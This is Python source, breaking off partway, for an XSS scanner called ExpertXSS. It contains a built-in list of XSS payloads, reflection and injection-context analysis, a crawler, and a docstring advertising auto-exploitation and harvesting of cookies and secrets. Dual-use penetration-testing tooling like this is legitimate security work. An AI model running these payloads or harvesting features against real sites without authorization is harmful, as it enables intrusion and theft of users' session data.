#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ExpertXSS — Enhanced XSS & Reflection Scanner (v4.3)
Author: Sudo3rs
License: MIT

FOR AUTHORIZED TESTING ONLY. Use on systems you own or are explicitly permitted to test.

Highlights
- Interactive wizard mode (--wizard, or just run with no URL on a terminal)
- Real two-phase strategy: per-parameter reflection discovery → targeted payload tests
  on reflecting params only (use --full to test everything)
- Response-anchored confirmation: severity is derived from the *reflected slice*,
  never from the string we sent, so escaped reflections cannot masquerade as hits
- AUTO-EXPLOIT (--autoexploit): deep context fingerprinting, context-aware breakout
  payload synthesis, filter-evasion variants, weaponized PoC generation
- AUTO-DUMP (--autodump): post-exploitation dossier per PoC — DOM inventory, forms,
  meta tags, headers, cookies, regex-harvested secrets/tokens
- PERSISTENCE: stored-XSS verification (--persist-check), OOB callback listener
  (--listen), resumable scan state (--state-file/--resume), session save/load
  (--session-file), and continuous monitoring (--watch)
- Concurrent crawler (thread pool, depth-batched BFS)
- Crawl mode: discover URLs & forms (respects robots.txt by default; can ignore)
- Header injection tests: Referer, X-Forwarded-For, X-Api-Version, etc.
- Lightweight DOM-sink scan (source -> sink flow inside <script> blocks)
- Security headers audit: CSP, X-Content-Type-Options, Referrer-Policy, etc.
- Output: colored CLI summary + JSON/CSV + Markdown + self-contained HTML report
- Robust networking: proxy/SOCKS, keep-alive pooling, retries, backoff, rate limiting
- Verbosity control (-v/--debug/-q), graceful Ctrl-C with partial-result saving

Fixed in 4.3
- wizard aborts cleanly on EOF instead of spinning on an empty URL
- rate limiter reserves a slot under the lock and sleeps outside it, so concurrency works
- JS state machine no longer bails on a trailing // comment without a newline
- crawler fetches concurrently via a depth-batched thread pool
- WAF detection scores headers/error-page markers instead of substring-matching the body
- cookies go through the cookiejar so redirects and merging behave natively
- html5lib dropped from the dependency list

Dependencies
    pip install requests beautifulsoup4 colorama tqdm lxml
    # For SOCKS proxy support: pip install requests[socks]
    # For browser-verified exploits: pip install playwright && playwright install chromium

Examples
    python ExpertXSS.py --wizard
    python ExpertXSS.py -u "https://target.tld/search?q=test" --autoexploit --autodump
    python ExpertXSS.py -u "https://target.tld/search?q=test" --autoexploit \
        --persist-check --verify-browser --dump-match "AKIA[0-9A-Z]{16}"
    python ExpertXSS.py -u "https://target.tld/search?q=test" --autoexploit --listen --listen-port 8899
    python ExpertXSS.py --crawl -u https://target.tld --concurrency 10 --state-file run.json
    python ExpertXSS.py --crawl -u https://target.tld --state-file run.json --resume
    python ExpertXSS.py -u https://target.tld/x --watch 300 --autodump
"""

from __future__ import annotations
import argparse
import base64
import concurrent.futures
import csv
import hashlib
import html
import json
import logging
import os
import queue
import random
import re
import sys
import threading
import time
import urllib.parse
from dataclasses import dataclass, field, asdict
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any, Dict, List, Optional, Tuple, Iterable, Set

import requests
from bs4 import BeautifulSoup
from colorama import Fore, Style, init as colorama_init
from tqdm import tqdm
from urllib import robotparser

# --------------------------------------------------------------------------------------
# Constants & Globals
# --------------------------------------------------------------------------------------
APP_NAME = "ExpertXSS"
APP_VERSION = "4.3"

XSS_PAYLOADS_URL = "https://raw.githubusercontent.com/payloadbox/xss-payload-list/refs/heads/master/Intruder/xss-payload-list.txt"
USER_AGENTS_URL  = "https://gist.githubusercontent.com/pzb/b4b6f57144aea7827ae4/raw/cf847b76a142955b1410c8bcef3aabe221a63db1/user-agents.txt"

XSS_PAYLOADS_FILE        = "xss_payloads.txt"
USER_AGENTS_FILE         = "user_agents.txt"
XSS_HEADER_CACHE_FILE    = "xss_header.cache"
UA_HEADER_CACHE_FILE     = "ua_header.cache"

DEFAULT_MARKER_PREFIX = "XSSX_"
_marker_prefix = DEFAULT_MARKER_PREFIX  # overridable via --marker-prefix

print_lock = threading.Lock()

# Verbosity levels
LVL_QUIET, LVL_NORMAL, LVL_VERBOSE, LVL_DEBUG = 0, 1, 2, 3
_verbosity = LVL_NORMAL
_use_color = True
_log_fh = None  # optional plain-text log file handle


class PayloadFileError(RuntimeError):
    """Raised when a user-supplied payload file cannot be read (library-friendly)."""


def set_verbosity(level: int):
    global _verbosity
    _verbosity = level


def set_color(enabled: bool):
    global _use_color
    _use_color = enabled
    colorama_init(autoreset=True, strip=not enabled)


colorama_init(autoreset=True)

# --------------------------------------------------------------------------------------
# Logging / pretty output
# --------------------------------------------------------------------------------------

def _c(text: str, color: str) -> str:
    return f"{color}{text}{Style.RESET_ALL}" if _use_color else text


def _emit(msg: str, color: str, min_level: int = LVL_NORMAL, stream=None):
    if _verbosity >= min_level:
        with print_lock:
            print(_c(msg, color), file=stream or sys.stdout)
    if _log_fh:
        try:
            # strip ANSI for the log file
            with print_lock:
                _log_fh.write(re.sub(r"\x1b\[[0-9;]*m", "", msg) + "\n")
                _log_fh.flush()
        except Exception:
            pass


def log_info(msg: str):    _emit(msg, Fore.CYAN, LVL_NORMAL)
def log_ok(msg: str):      _emit(msg, Fore.GREEN, LVL_NORMAL)
def log_warn(msg: str):    _emit(msg, Fore.YELLOW, LVL_NORMAL, stream=sys.stderr)
def log_err(msg: str):     _emit(msg, Fore.RED, LVL_QUIET, stream=sys.stderr)
def log_verbose(msg: str): _emit(msg, Fore.BLUE, LVL_VERBOSE)
def log_debug(msg: str):   _emit("[debug] " + msg, Style.DIM + Fore.WHITE, LVL_DEBUG)


def dedupe_lines(text: str) -> List[str]:
    lines = [ln.strip() for ln in text.splitlines() if ln.strip()]
    return sorted(set(lines))


# --------------------------------------------------------------------------------------
# Utilities
# --------------------------------------------------------------------------------------

def banner() -> str:
    title = f"{APP_NAME} v{APP_VERSION}"
    lines = [
        "",
        _c("  ███████╗██╗  ██╗██████╗ ███████╗██████╗ ████████╗", Fore.MAGENTA),
        _c("  ██╔════╝╚██╗██╔╝██╔══██╗██╔════╝██╔══██╗╚══██╔══╝", Fore.MAGENTA),
        _c("  █████╗   ╚███╔╝ ██████╔╝█████╗  ██████╔╝   ██║   ", Fore.MAGENTA),
        _c("  ██╔══╝   ██╔██╗ ██╔═══╝ ██╔══╝  ██╔══██╗   ██║   ", Fore.MAGENTA),
        _c("  ███████╗██╔╝ ██╗██║     ███████╗██║  ██║   ██║   ", Fore.MAGENTA),
        _c("  ╚══════╝╚═╝  ╚═╝╚═╝     ╚══════╝╚═╝  ╚═╝   ╚═╝   ", Fore.MAGENTA),
        _c(f"        XSS & Reflection Scanner  ·  {title}  ·  by Sudo3rs", Fore.CYAN),
        _c("        For AUTHORIZED testing only.", Style.DIM + Fore.YELLOW),
        "",
    ]
    return "\n".join(lines)


def fetch_remote_file(url: str, local_file: str, header_cache_file: str) -> List[str]:
    """Conditional GET with ETag/Last-Modified caching; falls back to local copy."""
    headers = {}
    etag = last_modified = None

    if os.path.exists(header_cache_file):
        try:
            with open(header_cache_file, "r", encoding="utf-8", errors="ignore") as f:
                for line in f.read().splitlines():
                    if line.startswith("ETag:"):
                        etag = line.split("ETag:", 1)[1].strip()
                    elif line.startswith("Last-Modified:"):
                        last_modified = line.split("Last-Modified:", 1)[1].strip()
        except Exception:
            pass

    if etag:
        headers["If-None-Match"] = etag
    if last_modified:
        headers["If-Modified-Since"] = last_modified

    try:
        r = requests.get(url, headers=headers, timeout=12)
        if r.status_code == 304 and os.path.exists(local_file):
            log_verbose(f"[cache] {os.path.basename(local_file)} unchanged; using local copy")
            with open(local_file, "r", encoding="utf-8", errors="ignore") as f:
                return dedupe_lines(f.read())
        if r.status_code == 200:
            with open(local_file, "w", encoding="utf-8", errors="ignore") as f:
                f.write(r.text)
            with open(header_cache_file, "w", encoding="utf-8", errors="ignore") as f:
                if "ETag" in r.headers:
                    f.write(f"ETag:{r.headers['ETag']}\n")
                if "Last-Modified" in r.headers:
                    f.write(f"Last-Modified:{r.headers['Last-Modified']}\n")
            return dedupe_lines(r.text)
        log_warn(f"[cache] Failed to fetch {url} (HTTP {r.status_code}). Falling back...")
    except requests.RequestException as e:
        log_warn(f"[cache] Error fetching {url}: {e}. Falling back...")

    if os.path.exists(local_file):
        with open(local_file, "r", encoding="utf-8", errors="ignore") as f:
            return dedupe_lines(f.read())
    return []


# A compact, high-signal built-in payload set used when no network/file is available.
BUILTIN_PAYLOADS = [
    '<svg onload=alert(1)>',
    '<img src=x onerror=alert(1)>',
    '"><svg onload=alert(1)>',
    "'><svg onload=alert(1)>",
    '</script><svg onload=alert(1)>',
    '";alert(1);//',
    "';alert(1);//",
    "' onmouseover=alert(1) x='",
    '" onmouseover=alert(1) x="',
    '<a href="javascript:alert(1)">x</a>',
    '<details open ontoggle=alert(1)>',
    '<body onload=alert(1)>',
    'javascript:alert(1)',
    '<script>alert(1)</script>',
]


def get_xss_payloads(custom_file: Optional[str] = None, strict: bool = True) -> List[str]:
    """Load payloads. With strict=True a bad custom file raises PayloadFileError."""
    if custom_file:
        try:
            with open(custom_file, "r", encoding="utf-8", errors="ignore") as f:
                payloads = dedupe_lines(f.read())
        except OSError as e:
            if strict:
                raise PayloadFileError(f"cannot read payload file {custom_file!r}: {e}") from e
            log_warn(f"[payloads] {e}; using built-in payload set")
            return list(BUILTIN_PAYLOADS)
        if not payloads:
            if strict:
                raise PayloadFileError(f"payload file {custom_file!r} contains no usable lines")
            log_warn("[payloads] Custom payload file empty; using built-in payload set")
            return list(BUILTIN_PAYLOADS)
        log_info(f"[payloads] Loaded {len(payloads)} payloads from {custom_file}")
        return payloads
    payloads = fetch_remote_file(XSS_PAYLOADS_URL, XSS_PAYLOADS_FILE, XSS_HEADER_CACHE_FILE)
    if not payloads:
        log_warn("[payloads] Remote/local unavailable; using built-in payload set")
        payloads = list(BUILTIN_PAYLOADS)
    log_info(f"[payloads] {len(payloads)} payloads ready")
    return payloads


def get_user_agents() -> List[str]:
    uas = fetch_remote_file(USER_AGENTS_URL, USER_AGENTS_FILE, UA_HEADER_CACHE_FILE)
    return uas or ["Mozilla/5.0 (compatible; ExpertXSS/4.3)"]


def random_ua(uas: List[str]) -> str:
    return random.choice(uas) if uas else "Mozilla/5.0 (compatible; ExpertXSS/4.3)"


def encode_payload(payload: str, mode: Optional[str]) -> str:
    if not mode:
        return payload
    if mode == "url":
        return urllib.parse.quote(payload, safe="")
    if mode == "base64":
        return base64.b64encode(payload.encode()).decode()
    if mode == "double-url":
        return urllib.parse.quote(urllib.parse.quote(payload, safe=""), safe="")
    if mode == "html":
        return html.escape(payload)
    return payload


def marker_token() -> str:
    rnd = hashlib.sha1(os.urandom(16)).hexdigest()[:8]
    return f"{_marker_prefix}{rnd}"


def normalize_url(url: str) -> str:
    """Add a scheme if the user omitted it (wizard/CLI convenience)."""
    url = url.strip()
    if url and not re.match(r"^[a-zA-Z][a-zA-Z0-9+.-]*://", url):
        url = "https://" + url
    return url


def strip_query(url: str) -> str:
    """Drop the query/fragment so injected GET params fully replace the originals."""
    parts = urllib.parse.urlsplit(url)
    return urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, "", ""))


def trim(s: str, n: int) -> str:
    s = s.replace("\n", " ").replace("\r", " ")
    return s if len(s) <= n else s[: n - 1] + "…"


def shq(s: str) -> str:
    """POSIX shell single-quote a string."""
    return "'" + s.replace("'", "'\\''") + "'"


def safe_slug(s: str, n: int = 24) -> str:
    s = re.sub(r"[^A-Za-z0-9_.-]+", "-", s or "p").strip("-")
    return (s or "p")[:n]


def parse_cookie_header(raw: str) -> Dict[str, str]:
    """Split a raw 'a=b; c=d' Cookie header into a dict."""
    out: Dict[str, str] = {}
    for part in (raw or "").split(";"):
        part = part.strip()
        if not part or "=" not in part:
            continue
        k, v = part.split("=", 1)
        k = k.strip()
        if k:
            out[k] = v.strip()
    return out


def write_atomic(path: str, text: str):
    """Write via temp file + rename so a crash cannot truncate the target."""
    tmp = f"{path}.tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        f.write(text)
    os.replace(tmp, path)


# --------------------------------------------------------------------------------------
# Networking & Session
# --------------------------------------------------------------------------------------

class SessionManager:
    def __init__(self, proxies: Optional[Dict[str, str]], cookies: Optional[str], headers: List[str], uas: List[str],
                 timeout: float, rate: float, retries: int, backoff: float, pool: int = 10):
        self.session = requests.Session()
        self.proxies = proxies
        self.uas = uas
        self.timeout = timeout
        self.rate = rate
        self.retries = retries
        self.backoff = backoff
        self._next_slot = 0.0
        self._rate_lock = threading.Lock()

        # Keep-alive connection pool so concurrent workers reuse sockets.
        adapter = requests.adapters.HTTPAdapter(pool_connections=pool, pool_maxsize=pool, max_retries=0)
        self.session.mount("http://", adapter)
        self.session.mount("https://", adapter)

        self.session.headers.update({
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "User-Agent": random_ua(self.uas),
        })

        for h in headers or []:
            if ":" in h:
                k, v = h.split(":", 1)
                self.session.headers[k.strip()] = v.strip()

        if cookies:
            # Domain-less jar entries are sent to every host and survive redirects,
            # which a hand-set Cookie header does not.
            self.session.cookies.update(requests.utils.cookiejar_from_dict(parse_cookie_header(cookies)))

        if proxies:
            self.session.proxies.update(proxies)

    def _respect_rate(self):
        """Reserve a send slot under the lock, then sleep outside it."""
        if self.rate <= 0:
            return
        interval = 1.0 / self.rate
        with self._rate_lock:
            now = time.monotonic()
            slot = self._next_slot if self._next_slot > now else now
            wait = slot - now
            self._next_slot = slot + interval
        if wait > 0:
            time.sleep(wait)

    def _do(self, method: str, url: str, **kwargs) -> requests.Response:
        # rotate UA per request without mutating shared session state (thread-safe)
        req_headers = dict(kwargs.pop("headers", None) or {})
        req_headers.setdefault("User-Agent", random_ua(self.uas))
        kwargs["headers"] = req_headers

        self._respect_rate()
        last_exc: Optional[Exception] = None
        for attempt in range(1, self.retries + 1):
            try:
                r = self.session.request(method, url, timeout=self.timeout, **kwargs)
                return r
            except requests.RequestException as e:
                last_exc = e
                log_debug(f"{method} {url} attempt {attempt}/{self.retries} failed: {e}")
                if attempt == self.retries:
                    raise
                time.sleep(self.backoff * attempt)
        raise last_exc or RuntimeError("unreachable")

    def get(self, url: str, **kwargs) -> requests.Response:
        return self._do("GET", url, **kwargs)

    def post(self, url: str, **kwargs) -> requests.Response:
        return self._do("POST", url, **kwargs)

    def export_session(self) -> Dict[str, Any]:
        return {
            "cookies": requests.utils.dict_from_cookiejar(self.session.cookies),
            "headers": {k: v for k, v in self.session.headers.items()
                        if k.lower() not in ("cookie", "user-agent", "accept", "accept-language")},
        }

    def import_session(self, data: Dict[str, Any]):
        cookies = data.get("cookies") or {}
        if cookies:
            self.session.cookies.update(requests.utils.cookiejar_from_dict(cookies))
        for k, v in (data.get("headers") or {}).items():
            self.session.headers[k] = v


# --------------------------------------------------------------------------------------
# Findings, severity & analysis
# --------------------------------------------------------------------------------------

SEVERITY_ORDER = {"High": 3, "Medium": 2, "Low": 1, "Info": 0}
SEVERITY_COLOR = {
    "High": Fore.RED + Style.BRIGHT,
    "Medium": Fore.YELLOW + Style.BRIGHT,
    "Low": Fore.CYAN,
    "Info": Style.DIM + Fore.WHITE,
}


@dataclass
class Finding:
    url: str
    method: str
    location: str   # query|body|form|header|dom
    param: str
    context: str    # HTML|Attr|JS|Comment|Unknown
    reflected: str  # raw|html|url|double-url|none
    marker: str
    payload: Optional[str]
    evidence: str
    status: int
    severity: str = "Info"
    confidence: str = "Tentative"
    note: str = ""
    security_headers: Dict[str, str] = field(default_factory=dict)

    def key(self) -> Tuple:
        return (self.url, self.method, self.location, self.param, self.payload, self.reflected, self.note)


SECURITY_HEADERS = [
    "Content-Security-Policy",
    "X-Content-Type-Options",
    "Referrer-Policy",
    "X-Frame-Options",
    "Permissions-Policy",
    "Cross-Origin-Opener-Policy",
    "Cross-Origin-Resource-Policy",
]


def audit_security_headers(resp: requests.Response) -> Dict[str, str]:
    return {h: resp.headers.get(h, "(missing)") for h in SECURITY_HEADERS}


def reflection_style(resp_text: str, token: str) -> Tuple[str, int]:
    """Returns (style, index) where style in {raw, html, url, double-url, none}."""
    idx = resp_text.find(token)
    if idx != -1:
        return ("raw", idx)
    idx = resp_text.find(html.escape(token))
    if idx != -1:
        return ("html", idx)
    url1 = urllib.parse.quote(token, safe="")
    idx = resp_text.find(url1)
    if idx != -1:
        return ("url", idx)
    idx = resp_text.find(urllib.parse.quote(url1, safe=""))
    if idx != -1:
        return ("double-url", idx)
    return ("none", -1)


# Characters that allow breaking out of a context into script execution.
BREAKOUT_CHARS = ['<', '>', '"', "'", '`']


def _locate_payload(resp_text: str, token: Optional[str], payload: str) -> Optional[Tuple[int, bool]]:
    """Find the payload in the response. Returns (index, is_escaped) or None.

    Search order deliberately prefers an *unescaped* occurrence, and scopes the search
    around the reflection marker first so an unrelated raw echo elsewhere on the page
    (search box, breadcrumb, "you searched for…") cannot hijack the verdict.
    """
    if not payload:
        return None
    escaped = html.escape(payload)
    windows: List[Tuple[int, int]] = []
    if token:
        ti = resp_text.find(token)
        if ti != -1:
            windows.append((max(0, ti - 400), min(len(resp_text), ti + len(payload) + 400)))
    windows.append((0, len(resp_text)))

    for start, end in windows:
        chunk = resp_text[start:end]
        i = chunk.find(payload)
        if i != -1:
            return start + i, False
    for start, end in windows:
        chunk = resp_text[start:end]
        i = chunk.find(escaped)
        if i != -1:
            return start + i, True
    return None


_CTX_LABELS = {
    "html": "HTML",
    "rawelem": "HTML",
    "comment": "Comment",
    "attr_dq": "Attr",
    "attr_sq": "Attr",
    "attr_unquoted": "Attr",
    "attr_bare": "Attr",
    "js_sq": "JS",
    "js_dq": "JS",
    "js_bt": "JS",
    "js_bare": "JS",
    "js_comment": "JS",
    "unknown": "Unknown",
}

_EXECUTABLE_KINDS = frozenset(_CTX_LABELS) - {"unknown"}


def ctx_label(kind: str) -> str:
    return _CTX_LABELS.get(kind, "Unknown")


def classify_payload(resp_text: str, token: str, payload: str, kind: str) -> Tuple[str, str, str]:
    """Decide (severity, confidence, note) from what the *response* actually contains.

    The reflected slice is re-read from the body; the characters are compared there,
    not in the string we transmitted.
    """
    hit = _locate_payload(resp_text, token, payload)
    if hit is None:
        style, _ = reflection_style(resp_text, token)
        if style == "raw":
            return ("Low", "Tentative", "Marker reflected raw but payload was modified or filtered")
        if style != "none":
            return ("Info", "Tentative", f"Marker reflected as '{style}'; payload fully mangled")
        return ("Info", "Tentative", "Payload absent from response")

    idx, is_escaped = hit
    if is_escaped:
        return ("Low", "Tentative", f"Payload reflected but HTML-escaped ({kind} context)")

    reflected_slice = resp_text[idx: idx + len(payload)]
    survivors = [c for c in BREAKOUT_CHARS if c in reflected_slice]
    if not survivors:
        return ("Medium", "Tentative",
                f"Payload reflected verbatim in {kind} but carries no breakout character")
    if kind not in _EXECUTABLE_KINDS:
        return ("Medium", "Tentative",
                f"Payload reflected unescaped, context unrecognised; breakout intact: {''.join(survivors)}")
    opener = payload[0] if payload[0] in BREAKOUT_CHARS else "none"
    return ("High", "Firm",
            f"Payload reflected unescaped in {kind} context; opener '{opener}', "
            f"breakout intact: {''.join(survivors)}")


# --------------------------------------------------------------------------------------
# DOM-sink scanning (lightweight source -> sink heuristic)
# --------------------------------------------------------------------------------------

DOM_SOURCES = [
    "location.hash", "location.search", "location.href", "location.pathname",
    "document.URL", "document.documentURI", "document.referrer", "document.cookie",
    "window.name", "localStorage", "sessionStorage", "URLSearchParams",
]
DOM_SINKS = [
    "innerHTML", "outerHTML", "insertAdjacentHTML", "document.write", "document.writeln",
    "eval(", "setTimeout(", "setInterval(", "Function(", "execScript", ".src=",
    "$(", ".html(", ".append(", ".after(", ".before(", "location.assign", "location.replace",
]


def dom_scan(html_text: str, url: str, status: int) -> List[Finding]:
    """Flag <script> blocks where a tainted source feeds a dangerous sink."""
    findings: List[Finding] = []
    try:
        soup = BeautifulSoup(html_text, "lxml")
    except Exception:
        soup = BeautifulSoup(html_text, "html.parser")
    for script in soup.find_all("script"):
        code = script.string or script.get_text() or ""
        if not code:
            continue
        sources = [s for s in DOM_SOURCES if s in code]
        sinks = [s for s in DOM_SINKS if s in code]
        if sources and sinks:
            evidence = trim(code.strip(), 240)
            findings.append(Finding(
                url=url, method="GET", location="dom", param=",".join(sources[:3]),
                context="JS", reflected="n/a", marker="", payload=None,
                evidence=evidence, status=status, severity="Low", confidence="Tentative",
                note=f"Potential DOM XSS: source({', '.join(sources[:3])}) -> sink({', '.join(sinks[:3])})",
            ))
    return findings


# --------------------------------------------------------------------------------------
# Crawler & Target discovery
# --------------------------------------------------------------------------------------

@dataclass
class Target:
    url: str
    method: str
    params: Dict[str, str]
    location: str  # query|body|form
    form_meta: Optional[Dict[str, str]] = None
    reflecting_params: List[str] = field(default_factory=list)


class Crawler:
    """Depth-batched BFS with a thread pool. Shared state is only touched by the caller."""

    def __init__(self, base_url: str, session: SessionManager, respect_robots: bool, max_pages: int, max_depth: int,
                 allow_external: bool, dom: bool = True, concurrency: int = 6,
                 seed_visited: Optional[Iterable[str]] = None):
        self.base_url = base_url.rstrip('/')
        self.session = session
        self.parsed_base = urllib.parse.urlparse(self.base_url)
        self.respect_robots = respect_robots
        self.max_pages = max_pages
        self.max_depth = max_depth
        self.allow_external = allow_external
        self.dom = dom
        self.concurrency = max(1, concurrency)

        self.visited: Set[str] = set(seed_visited or ())
        self.targets: List[Target] = []
        self.dom_findings: List[Finding] = []
        self.rp = robotparser.RobotFileParser()
        self._init_robots()

    def _init_robots(self):
        if not self.respect_robots:
            return
        robots_url = urllib.parse.urljoin(self.base_url + '/', 'robots.txt')
        try:
            self.rp.set_url(robots_url)
            self.rp.read()
        except Exception:
            pass

    def allowed(self, url: str) -> bool:
        if not self.respect_robots:
            return True
        try:
            return self.rp.can_fetch("*", url)
        except Exception:
            return True

    def same_scope(self, url: str) -> bool:
        if self.allow_external:
            return True
        return urllib.parse.urlparse(url).netloc == self.parsed_base.netloc

    def normalize(self, url: str, base: str) -> Optional[str]:
        try:
            if url.startswith('javascript:') or url.startswith('mailto:') or url.startswith('#'):
                return None
            u = urllib.parse.urljoin(base, url)
            if urllib.parse.urlparse(u).scheme not in ("http", "https"):
                return None
            return urllib.parse.urldefrag(u)[0]
        except Exception:
            return None

    def _param_target(self, url: str) -> Optional[Target]:
        q = urllib.parse.parse_qs(urllib.parse.urlsplit(url).query, keep_blank_values=True)
        if not q:
            return None
        return Target(url=url, method="GET",
                      params={k: (v[0] if v else "") for k, v in q.items()}, location="query")

    def _form_targets(self, url: str, html_text: str) -> List[Target]:
        out: List[Target] = []
        try:
            soup = BeautifulSoup(html_text, "lxml")
        except Exception:
            soup = BeautifulSoup(html_text, "html.parser")
        for form in soup.find_all("form"):
            method = (form.get("method") or "get").upper()
            action = form.get("action") or url
            form_url = urllib.parse.urljoin(url, action)
            inputs: Dict[str, str] = {}
            for k, v in urllib.parse.parse_qs(urllib.parse.urlsplit(form_url).query,
                                              keep_blank_values=True).items():
                inputs[k] = v[0] if v else ""
            for inp in form.find_all(["input", "textarea", "select"]):
                name = inp.get("name")
                if not name:
                    continue
                inputs[name] = inp.get("value", "")
            if inputs:
                out.append(Target(url=form_url, method=method, params=inputs, location="form",
                                  form_meta={"action": action, "method": method}))
        return out

    def _links(self, url: str, html_text: str) -> List[str]:
        found: List[str] = []
        try:
            soup = BeautifulSoup(html_text, "lxml")
        except Exception:
            soup = BeautifulSoup(html_text, "html.parser")
        for a in soup.find_all("a", href=True):
            u2 = self.normalize(a["href"], url)
            if not u2 or not self.same_scope(u2):
                continue
            found.append(u2)
        return found

    def _fetch_page(self, item: Tuple[str, int]) -> Tuple[Tuple[str, int], List[str], List[Target], List[Finding]]:
        url, depth = item
        links: List[str] = []
        targets: List[Target] = []
        domf: List[Finding] = []
        if not self.allowed(url):
            log_verbose(f"[robots] Skipping disallowed URL: {url}")
            return item, links, targets, domf
        try:
            resp = self.session.get(url)
        except requests.RequestException as e:
            log_verbose(f"[crawl] {url} failed: {e}")
            return item, links, targets, domf
        text = resp.text
        pt = self._param_target(url)
        if pt:
            targets.append(pt)
        targets.extend(self._form_targets(url, text))
        if self.dom:
            domf.extend(dom_scan(text, url, resp.status_code))
        if depth < self.max_depth:
            links = self._links(url, text)
        return item, links, targets, domf

    def crawl(self) -> List[Target]:
        frontier: List[Tuple[str, int]] = [(self.base_url, 0)]
        self.visited.add(self.base_url)
        pages = 0
        pbar = tqdm(total=self.max_pages, desc="Crawl", unit="page", disable=_verbosity < LVL_NORMAL)

        with concurrent.futures.ThreadPoolExecutor(max_workers=self.concurrency) as ex:
            while frontier and pages < self.max_pages:
                batch = frontier[: max(1, min(len(frontier), self.max_pages - pages))]
                frontier = frontier[len(batch):]
                for item, links, targets, domf in ex.map(self._fetch_page, batch):
                    pages += 1
                    pbar.update(1)
                    self.targets.extend(targets)
                    self.dom_findings.extend(domf)
                    if item[1] + 1 <= self.max_depth:
                        for u2 in links:
                            if u2 in self.visited:
                                continue
                            self.visited.add(u2)
                            frontier.append((u2, item[1] + 1))
        pbar.close()
        log_info(f"[crawl] Visited {pages} page(s); discovered {len(self.targets)} target(s)")
        return self.targets


# ======================================================================================
# CONTEXT FINGERPRINTING
# ======================================================================================

@dataclass
class ContextInfo:
    kind: str                 # see _CTX_LABELS
    tag: str = ""
    attr: str = ""
    quote: str = ""
    detail: str = ""


# Attribute sub-states, mutually exclusive so nothing is ambiguous.
_A_BARE, _A_NAME, _A_EQ, _A_UNQ, _A_DQ, _A_SQ = "bare", "name", "eq", "unquoted", "dq", "sq"


def _scan_js_state(code: str) -> Optional[str]:
    """Return the JS string delimiter we end up inside (', \", `) or None."""
    state: Optional[str] = None
    i, n = 0, len(code)
    while i < n:
        ch = code[i]
        if state is None:
            if ch == "/" and i + 1 < n and code[i + 1] == "/":
                j = code.find("\n", i)
                if j == -1:
                    break            # trailing // comment, no newline: nothing follows
                i = j + 1
                continue
            if ch == "/" and i + 1 < n and code[i + 1] == "*":
                j = code.find("*/", i)
                if j == -1:
                    break            # unterminated block comment
                i = j + 2
                continue
            if ch in "'\"`":
                state = ch
        else:
            if ch == "\\":
                i += 2
                continue
            if ch == state:
                state = None
        i += 1
    return state


def _scan_attr_state(frag: str) -> Tuple[str, str, str]:
    """Parse '<tag ...' and return (state, attribute_name, open_quote).

    state is one of _A_BARE (between attributes), _A_NAME (typing an attribute
    name), _A_EQ (just after '='), _A_UNQ (inside an unquoted value),
    _A_DQ / _A_SQ (inside a quoted value). Exactly one meaning per state.
    """
    m = re.match(r"<\s*[a-zA-Z][\w:-]*", frag)
    rest = frag[m.end():] if m else frag
    state = _A_BARE
    attr = ""
    name = ""
    quote = ""

    for ch in rest:
        if state in (_A_DQ, _A_SQ):
            if ch == quote:
                state, quote = _A_BARE, ""
            continue
        if state == _A_UNQ:
            if ch.isspace() or ch == ">":
                state = _A_BARE
            continue
        if state == _A_NAME:
            if ch == "=":
                attr = name
                name = ""
                state = _A_EQ
            elif ch.isspace() or ch == ">":
                state = _A_BARE
            else:
                name += ch
            continue
        if state == _A_EQ:
            if ch in "\"'":
                state = _A_DQ if ch == '"' else _A_SQ
                quote = ch
            elif ch == ">":
                state = _A_BARE
            elif not ch.isspace():
                state = _A_UNQ
            continue
        # _A_BARE
        if ch == "=":
            state = _A_EQ
        elif ch == ">":
            state = _A_BARE
        elif ch in "\"'":
            state = _A_DQ if ch == '"' else _A_SQ
            quote = ch
        elif not ch.isspace():
            state = _A_NAME
            name = ch

    return state, attr, quote


def deep_context(html_text: str, idx: int) -> ContextInfo:
    """Fingerprint the injection point with a real quote/comment state machine."""
    left = html_text[max(0, idx - 900):idx]
    low = left.lower()

    for tag in ("textarea", "title", "xmp", "noscript"):
        o, c = low.rfind(f"<{tag}"), low.rfind(f"</{tag}")
        if o != -1 and o > c:
            return ContextInfo(kind="rawelem", tag=tag, detail=f"inside <{tag}> raw-text element")

    so, sc = low.rfind("<script"), low.rfind("</script")
    if so != -1 and so > sc:
        code = left[so:]
        gt = code.find(">")
        code = code[gt + 1:] if gt != -1 else ""
        if low.rfind("<!--") > low.rfind("-->"):
            return ContextInfo(kind="js_comment", tag="script", detail="inside <!-- --> within <script>")
        state = _scan_js_state(code)
        if state == "'":
            return ContextInfo(kind="js_sq", tag="script", quote="'", detail="inside single-quoted JS string")
        if state == '"':
            return ContextInfo(kind="js_dq", tag="script", quote='"', detail="inside double-quoted JS string")
        if state == "`":
            return ContextInfo(kind="js_bt", tag="script", quote="`", detail="inside JS template literal")
        return ContextInfo(kind="js_bare", tag="script", detail="inside <script> code block")

    if low.rfind("<!--") > low.rfind("-->"):
        return ContextInfo(kind="comment", detail="inside an HTML comment")

    lt, gt2 = left.rfind("<"), left.rfind(">")
    if lt > gt2:
        frag = left[lt:]
        m = re.match(r"<\s*([a-zA-Z][\w:-]*)", frag)
        tag = m.group(1).lower() if m else ""
        state, attr, quote = _scan_attr_state(frag)
        if state == _A_DQ:
            return ContextInfo(kind="attr_dq", tag=tag, attr=attr, quote='"', detail=f'inside "{attr}" value')
        if state == _A_SQ:
            return ContextInfo(kind="attr_sq", tag=tag, attr=attr, quote="'", detail=f"inside '{attr}' value")
        if state in (_A_UNQ, _A_EQ):
            return ContextInfo(kind="attr_unquoted", tag=tag, attr=attr, detail=f"inside unquoted {attr} value")
        return ContextInfo(kind="attr_bare", tag=tag, detail=f"between attributes of <{tag}>")

    return ContextInfo(kind="html", detail="HTML body text")


def detect_context(html_text: str, idx: int) -> str:
    """Backwards-compatible coarse label (HTML|Attr|JS|Comment|Unknown)."""
    return ctx_label(deep_context(html_text, idx).kind)


# ======================================================================================
# OOB CALLBACK LISTENER (persistence for blind / stored vectors)
# ======================================================================================

class _OobHandler(BaseHTTPRequestHandler):
    server_version = "ExpertXSS-OOB"
